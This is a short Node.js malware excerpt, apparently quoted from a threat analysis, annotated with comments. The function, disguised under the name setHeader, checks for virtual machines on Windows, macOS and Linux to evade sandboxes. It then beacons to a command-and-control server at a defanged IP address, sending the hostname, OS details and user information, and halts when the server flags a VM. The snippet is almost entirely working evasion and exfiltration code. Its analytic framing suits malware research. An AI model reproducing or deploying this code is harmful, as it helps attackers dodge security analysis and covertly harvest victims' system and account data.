// VM, sandbox check, and initial C2 beacon
const setHeader = async function () {
  try {
    let isVM = false;

    if (os.platform() == "win32") {
      
      // Windows: check model/manufacturer for VM vendors
      let output = execSync("wmic computersystem get model,manufacturer", { windowsHide: true });
      output = output.toString().toLowerCase();
      if (output.includes("vmware") ||
          output.includes("virtualbox") ||
          output.includes("microsoft corporation") ||
          output.includes("qemu")) {
        isVM = true;
      }

    } else if (os.platform() == "darwin") {
      
      // macOS: inspect hardware profile for virtualization markers
      let output = execSync("system_profiler SPHardwareDataType", { windowsHide: true });
      output = output.toString().toLowerCase();
      if (/vmware|virtualbox|qemu|parallels|virtual/i.test(output)) isVM = true;

    } else if (os.platform() == "linux") {
      
      // Linux: scan /proc/cpuinfo for hypervisor strings
      let output = fs.readFileSync("/proc/cpuinfo", "utf8").toLowerCase();
      if (/hypervisor|vmware|virtio|kvm|qemu|xen/i.test(output)) isVM = true;
    }

    // Send host fingerprint and VM flag to C2
    const result = await axios.post(
      "http://144[.]172[.]104[.]117:5918/api/service/process/" + uid,
      {
        OS:       os.type(),
        platform: os.platform(),
        release:  os.release() + (isVM ? " (VM)" : " (Local)"),
        host:     os.hostname(),
        userinfo: os.userInfo(),
        uid,
        t: 66
      }
    );

    // C2 tells client to stop if flagged as VM
    if (result.data && result.data.release.includes("(VM)")) {
      return false;
    } else {
      return true;
    }

  } catch (e) {
    console.log(e.message);
    return true;
  }
}

